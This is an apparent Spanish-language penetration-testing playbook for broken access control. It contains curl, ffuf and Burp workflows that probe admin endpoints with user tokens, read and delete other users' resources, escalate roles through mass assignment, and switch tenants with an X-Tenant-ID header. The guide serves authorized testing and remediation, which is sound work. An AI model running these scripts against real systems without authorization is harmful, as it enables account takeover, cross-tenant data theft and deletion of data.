---
name: pruebas-de-control-de-acceso-roto
description: Prueba sistemáticamente aplicaciones web y API en busca de control de acceso roto
  (OWASP A01:2021), incluyendo escalada de privilegios, ausencia de verificaciones a nivel de función, referencias
  directas a objetos inseguras y fuga de datos multiinquilino, usando Burp Suite con la extensión
  Authorize. Úsese durante pruebas de penetración autorizadas o auditorías de autorización
  RBAC/multiinquilino.
domain: cybersecurity
subdomain: web-application-security
tags:
- pruebas-de-penetracion
- control-de-acceso
- autorizacion
- owasp
- escalada-de-privilegios
- seguridad-web
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1068
---

# Pruebas de Control de Acceso Roto

## Cuándo Usar

- Durante pruebas de penetración autorizadas como la evaluación principal para OWASP A01:2021 - Control de Acceso Roto
- Al evaluar implementaciones de control de acceso basado en roles (RBAC) en todos los endpoints de la aplicación
- Para probar aplicaciones multiinquilino donde los usuarios de una organización no deben acceder a los datos de otra
- Al evaluar endpoints de API en busca de verificaciones de autorización ausentes o inconsistentes
- Durante auditorías de seguridad donde la escalada de privilegios y el acceso no autorizado son preocupaciones principales

## Requisitos Previos

- **Autorización**: Acuerdo escrito de pruebas de penetración para el objetivo
- **Burp Suite Professional**: Con la extensión Authorize para pruebas automatizadas de control de acceso
- **Múltiples cuentas de prueba**: Cuentas en cada nivel de rol (admin, manager, user, guest)
- **Matriz de roles de la aplicación**: Documentación de aquello a lo que cada rol debe y no debe acceder
- **curl/httpie**: Para pruebas manuales de endpoints con diferentes contextos de autenticación
- **ffuf**: Para descubrir endpoints ocultos que pueden carecer de controles de acceso

## Flujo de Trabajo

### Paso 1: Mapear Todos los Endpoints y Crear Matriz de Control de Acceso

Documente cada endpoint y el nivel de acceso esperado para cada rol.

```bash
# Extract all endpoints from Burp Site Map
# Target > Site Map > Right-click > Copy URLs in this host

# Build a matrix of endpoints vs roles:
# | Endpoint              | Admin | Manager | User | Guest |
# |-----------------------|-------|---------|------|-------|
# | GET /admin/dashboard  | Allow | Deny    | Deny | Deny  |
# | GET /api/users        | Allow | Allow   | Deny | Deny  |
# | PUT /api/users/{id}   | Allow | Deny    | Own  | Deny  |
# | DELETE /api/posts/{id} | Allow | Allow   | Own  | Deny  |

# Discover hidden endpoints
ffuf -u "https://target.example.com/FUZZ" \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -mc 200,301,302,403 -fc 404 \
  -H "Authorization: Bearer $USER_TOKEN" \
  -o endpoints.json -of json

# API endpoint discovery
ffuf -u "https://target.example.com/api/v1/FUZZ" \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,201,204,301,302,401,403,405 -fc 404 \
  -H "Authorization: Bearer $USER_TOKEN"
```

### Paso 2: Configurar Pruebas Automatizadas de Control de Acceso

Configure la extensión Burp Authorize para pruebas paralelas basadas en roles.

```
# Install Authorize extension:
# Burp > Extender > BApp Store > Search "Authorize" > Install

# Configuration for three-tier testing:
# 1. Browse the application as Admin (capture all requests)
# 2. In Authorize tab:
#    a. Add Regular User's session token in "Replace cookies/headers"
#    b. Optionally add a second row for Unauthenticated (no auth header)

# Example header replacement setup:
# Row 1 (Low-privilege user):
#   Cookie: session=low_priv_user_session
#   Authorization: Bearer low_priv_token
#
# Row 2 (Unauthenticated):
#   [Empty - removes all auth headers]

# Enable interception in Authorize:
# - Check "Intercept requests from Proxy"
# - Check "Intercept requests from Repeater"

# Authorize shows results as:
# Green  = Properly restricted (different response for different user)
# Red    = POTENTIALLY VULNERABLE (same response regardless of role)
# Orange = Uncertain (needs manual verification)
```

### Paso 3: Probar Escalada de Privilegios Vertical

Intente acceder a funcionalidades de mayores privilegios con cuentas de menores privilegios.

```bash
# Collect tokens for each role
ADMIN_TOKEN="Bearer admin_jwt_here"
MANAGER_TOKEN="Bearer manager_jwt_here"
USER_TOKEN="Bearer user_jwt_here"

# Test admin endpoints with user token
ADMIN_ENDPOINTS=(
  "GET /admin/dashboard"
  "GET /admin/users"
  "POST /admin/users/create"
  "PUT /admin/settings"
  "DELETE /admin/users/5"
  "GET /admin/logs"
  "GET /admin/reports/export"
  "POST /admin/backup"
)

for entry in "${ADMIN_ENDPOINTS[@]}"; do
  method=$(echo "$entry" | cut -d' ' -f1)
  endpoint=$(echo "$entry" | cut -d' ' -f2)
  echo -n "$method $endpoint (as user): "
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -X "$method" \
    -H "Authorization: $USER_TOKEN" \
    -H "Content-Type: application/json" \
    "https://target.example.com$endpoint")
  if [ "$status" == "200" ] || [ "$status" == "201" ]; then
    echo "VULNERABLE ($status)"
  else
    echo "OK ($status)"
  fi
done

# Test with method override headers
curl -s -o /dev/null -w "%{http_code}" \
  -X POST \
  -H "Authorization: $USER_TOKEN" \
  -H "X-HTTP-Method-Override: DELETE" \
  "https://target.example.com/admin/users/5"

# Test with different HTTP methods
for method in GET POST PUT PATCH DELETE OPTIONS HEAD; do
  echo -n "$method /admin/users: "
  curl -s -o /dev/null -w "%{http_code}" \
    -X "$method" \
    -H "Authorization: $USER_TOKEN" \
    "https://target.example.com/admin/users"
  echo
done
```

### Paso 4: Probar Escalada de Privilegios Horizontal

Verifique que los usuarios no puedan acceder a recursos pertenecientes a otros usuarios con el mismo nivel de privilegio.

```bash
# User A (ID: 101) testing access to User B's (ID: 102) resources
USER_A_TOKEN="Bearer user_a_jwt"

RESOURCES=(
  "/api/users/102/profile"
  "/api/users/102/orders"
  "/api/users/102/messages"
  "/api/users/102/documents"
  "/api/users/102/settings"
  "/api/users/102/payment-methods"
)

for resource in "${RESOURCES[@]}"; do
  echo -n "GET $resource: "
  response=$(curl -s -w "\n%{http_code}" \
    -H "Authorization: $USER_A_TOKEN" \
    "https://target.example.com$resource")
  status=$(echo "$response" | tail -1)
  body_len=$(echo "$response" | head -n -1 | wc -c)
  if [ "$status" == "200" ] && [ "$body_len" -gt 50 ]; then
    echo "VULNERABLE ($status, $body_len bytes)"
  else
    echo "OK ($status)"
  fi
done

# Test write operations across users
curl -s -X PUT \
  -H "Authorization: $USER_A_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name":"Hacked","email":"hacked@evil.com"}' \
  "https://target.example.com/api/users/102/profile" -w "%{http_code}"

# Test delete operations
curl -s -X DELETE \
  -H "Authorization: $USER_A_TOKEN" \
  "https://target.example.com/api/users/102/documents/1" -w "%{http_code}"
```

### Paso 5: Probar Control de Acceso a Nivel de Función

Verifique que las funciones específicas apliquen la autorización correctamente.

```bash
# Test unauthenticated access to protected endpoints
PROTECTED_ENDPOINTS=(
  "/api/user/profile"
  "/api/transactions"
  "/api/settings"
  "/admin/dashboard"
  "/api/export/users"
)

for endpoint in "${PROTECTED_ENDPOINTS[@]}"; do
  echo -n "No auth: GET $endpoint: "
  curl -s -o /dev/null -w "%{http_code}" \
    "https://target.example.com$endpoint"
  echo
done

# Test with expired/invalid tokens
curl -s -o /dev/null -w "%{http_code}" \
  -H "Authorization: Bearer invalid_token_here" \
  "https://target.example.com/api/user/profile"

# Test role manipulation in JWT claims
# If JWT contains role claim, try modifying it
# (requires JWT vulnerability - see JWT testing skill)

# Test parameter-based role escalation
curl -s -X PUT \
  -H "Authorization: $USER_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"role":"admin","is_admin":true,"permissions":["admin","superuser"]}' \
  "https://target.example.com/api/users/101/profile"

# Test registration with elevated role
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"email":"new@test.com","password":"Test123!","role":"admin"}' \
  "https://target.example.com/api/auth/register"
```

### Paso 6: Probar Aislamiento Multiinquilino

Verifique que los límites entre inquilinos se apliquen en aplicaciones multiinquilino.

```bash
# User in Tenant A testing access to Tenant B's resources
TENANT_A_TOKEN="Bearer tenant_a_user_jwt"

# Direct tenant resource access
curl -s -H "Authorization: $TENANT_A_TOKEN" \
  "https://target.example.com/api/organizations/tenant-b-id/users" | jq .

curl -s -H "Authorization: $TENANT_A_TOKEN" \
  "https://target.example.com/api/organizations/tenant-b-id/settings" | jq .

# Test tenant switching via header
curl -s -H "Authorization: $TENANT_A_TOKEN" \
  -H "X-Tenant-ID: tenant-b-id" \
  "https://target.example.com/api/users" | jq .

# Test tenant ID in request body
curl -s -X POST \
  -H "Authorization: $TENANT_A_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"tenant_id":"tenant-b-id","query":"SELECT * FROM users"}' \
  "https://target.example.com/api/reports/custom"

# Enumerate tenant IDs
ffuf -u "https://target.example.com/api/organizations/FUZZ" \
  -w <(seq 1 100) \
  -H "Authorization: $TENANT_A_TOKEN" \
  -mc 200 -t 10 -rate 20
```

## Conceptos Clave

| Concepto | Descripción |
|----------|-------------|
| **Escalada de Privilegios Vertical** | Usuario de menor privilegio que accede a funcionalidades de mayor privilegio (user -> admin) |
| **Escalada de Privilegios Horizontal** | Usuario que accede a recursos de otro usuario con el mismo nivel de privilegio |
| **Control de Acceso a Nivel de Función** | Verificaciones de autorización en funciones/características específicas independientemente de la URL |
| **RBAC** | Control de acceso basado en roles: permisos asignados a roles, roles asignados a usuarios |
| **ABAC** | Control de acceso basado en atributos: permisos basados en atributos de usuario/recurso/entorno |
| **Aislamiento Multiinquilino** | Garantizar la separación de datos y funcionalidades entre diferentes organizaciones/inquilinos |
| **Referencia Directa a Objetos Insegura** | Acceso a objetos manipulando identificadores sin verificaciones de autorización |
| **Verificación a Nivel de Función Ausente** | El endpoint existe pero no verifica si el solicitante tiene permiso para invocarlo |

## Herramientas y Sistemas

| Herramienta | Propósito |
|-------------|-----------|
| **Burp Suite Professional** | Interceptación de solicitudes y pruebas basadas en roles |
| **Authorize (Burp Extension)** | Pruebas automatizadas de control de acceso entre sesiones |
| **AutoRepeater (Burp Extension)** | Reproduce automáticamente solicitudes con diferentes contextos de autenticación |
| **Postman** | Pruebas de API con cambio de entorno entre roles |
| **ffuf** | Descubrimiento de endpoints ocultos que pueden carecer de controles de acceso |
| **OWASP ZAP** | Pruebas de control de acceso con escaneo consciente del contexto |

## Escenarios Comunes

### Escenario 1: Panel de Administración Sin Verificación de Autorización
El endpoint `/admin/dashboard` devuelve el panel de administración cuando se accede con el token de sesión de un usuario normal. El front-end oculta el menú de administración, pero el back-end no aplica verificaciones de rol.

### Escenario 2: Endpoint de API Sin Autorización
El endpoint `DELETE /api/users/{id}` verifica la autenticación (token válido) pero no la autorización (rol admin). Cualquier usuario autenticado puede eliminar la cuenta de cualquier otro usuario.

### Escenario 3: Fuga de Datos de Inquilinos
Una aplicación SaaS utiliza `tenant_id` en los encabezados de solicitud de la API. Cambiar el encabezado `X-Tenant-ID` al ID de otro inquilino devuelve sus datos, omitiendo el aislamiento de inquilinos.

### Escenario 4: Escalada de Rol por Asignación Masiva
El endpoint de actualización de perfil de usuario en `PUT /api/users/{id}` acepta un campo `role` en el cuerpo JSON. Enviar `"role":"admin"` junto con una actualización de perfil eleva al usuario a administrador.

## Formato de Salida

```
## Broken Access Control Assessment Report

**Target**: target.example.com
**Assessment Date**: 2024-01-15
**OWASP Category**: A01:2021 - Broken Access Control

### Access Control Matrix Results
| Endpoint | Admin | Manager | User | Guest | Expected | Actual |
|----------|-------|---------|------|-------|----------|--------|
| GET /admin/dashboard | 200 | 200 | 200 | 302 | Admin only | FAIL |
| DELETE /api/users/{id} | 200 | 200 | 200 | 401 | Admin only | FAIL |
| GET /api/users/other/profile | 200 | 200 | 200 | 401 | Own only | FAIL |
| PUT /api/users/other/settings | 200 | 200 | 200 | 401 | Own only | FAIL |
| GET /api/org/other-tenant | 200 | 200 | 200 | 401 | Same tenant | FAIL |

### Critical Findings
1. **Vertical Escalation**: Regular users can access /admin/* endpoints
2. **Horizontal IDOR**: Users can read/modify other users' profiles
3. **Tenant Isolation**: Cross-tenant data access via header manipulation
4. **Mass Assignment**: Role escalation via profile update endpoint

### Impact
- Complete administrative access for any authenticated user
- Full user data access across all accounts (15,000+ users)
- Cross-tenant data breach affecting 200+ organizations
- Account takeover via profile modification

### Recommendation
1. Implement server-side authorization checks on every endpoint
2. Use a centralized authorization middleware/framework
3. Enforce object-level authorization (verify ownership before access)
4. Validate tenant context server-side, never from client headers
5. Use allowlists for mass assignment (only permit expected fields)
6. Implement audit logging for all access control decisions
```
